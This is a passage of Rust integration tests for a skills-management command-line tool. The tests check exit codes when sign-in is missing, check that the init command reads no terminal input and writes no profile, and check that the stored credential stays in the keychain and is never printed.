        .find(|q| q.method.as_str() == "PUT")
        .unwrap();
    assert_eq!(body(&put), json!({"enabled": true}));
    let r = run(
        &host,
        &[
            "--json",
            "skills",
            "distribution",
            "pdf-tools@1.0.0",
            "maybe",
        ],
    );
    assert_eq!(r.code, 2);
}

// ------------------------------------------------------------------ sign-in

#[test]
fn without_a_credential_the_server_commands_exit_3_and_init_needs_none() {
    let s = control_plane();
    let host = TestHost::new();
    host.write_config(&format!(
        "current = \"local\"\n[profiles.local]\ncontrol_plane = \"{}\"\n",
        s.uri()
    ));
    let r = run(&host, &["--json", "skills", "versions", "pdf-tools"]);
    assert_eq!(r.code, 3, "{}", r.err);
    s.mount(
        Mock::given(method("GET"))
            .and(path("/v1/admin/skill-versions/other"))
            .respond_with(
                ResponseTemplate::new(401).set_body_json(json!({"detail": "Not authenticated"})),
            ),
    );
    let host = signed_in(&s);
    let r = run(&host, &["--json", "skills", "versions", "other"]);
    assert_eq!(r.code, 3);
    let r = run(&host, &["--json", "skills", "scans", "other@1.0.0"]);
    assert_eq!(r.code, 3);
}

#[test]
fn init_needs_no_profile_and_never_reads_the_terminal() {
    let host = TestHost::new().interactive().with_stdin(&["unread"]);
    let root = tempfile::tempdir().unwrap();
    let dir = root.path().display().to_string();
    let r = run(&host, &["skills", "init", "notes", "--dir", &dir]);
    assert_eq!(r.code, 0, "{}", r.err);
    assert!(
        r.out
            .contains("next: edit SKILL.md, then `brutor skills validate"),
        "{}",
        r.out
    );
    assert_eq!(host.stdin.lock().unwrap().len(), 1, "stdin was read");
    assert!(host.keychain().is_empty());
    assert!(host.config_text().is_empty(), "init wrote a profile");
}

#[test]
fn the_credential_is_never_printed_and_stays_in_the_keychain() {
    let s = control_plane();
    let host = signed_in(&s).with_env("BRUTOR_OUTPUT", "json");
    let r = run(&host, &["--verbose", "skills", "versions", "pdf-tools"]);
    assert_eq!(r.code, 0, "{}", r.err);
    json_of(&r, "SkillVersions");
    r.assert_hides(TOKEN);
    assert_eq!(
        host.keychain()
            .get(CredentialKind::Admin, &format!("local@{}", s.uri()))
            .as_deref(),
        Some(TOKEN)
    );
}
